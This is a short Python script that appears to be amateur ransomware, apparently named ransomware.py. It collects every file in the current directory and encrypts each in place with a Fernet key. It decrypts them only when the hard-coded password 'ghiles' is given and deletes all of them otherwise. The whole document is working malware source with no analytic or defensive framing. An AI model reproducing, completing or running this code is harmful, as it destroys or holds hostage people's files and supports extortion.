import os
from cryptography.fernet import Fernet

files = []
key = Fernet.generate_key()

def get_files():
    for file in os.listdir():
        if file in ["ransomware.py", "frame.py"]:
            continue
        if os.path.isfile(file):
            files.append(file)
get_files()

def delete_files():
    for file in files:
        os.remove(file)
            
def encrypt_files():
    for file in files:
        with open(file, "rb") as thefile:
            content = thefile.read()
        encrypted_content = Fernet(key).encrypt(content)
        
        with open(file, "wb") as thefile:
            thefile.write(encrypted_content)

def decrypt_files():  
    for file in files:
        with open(file, "rb") as thefile:
            content = thefile.read()
        decrypted_content = Fernet(key).decrypt(content)
        with open(file, "wb") as thefile:
            thefile.write(decrypted_content)

def check_password(password):
    if password == "ghiles":
        decrypt_files()  
    else:
        delete_files()
        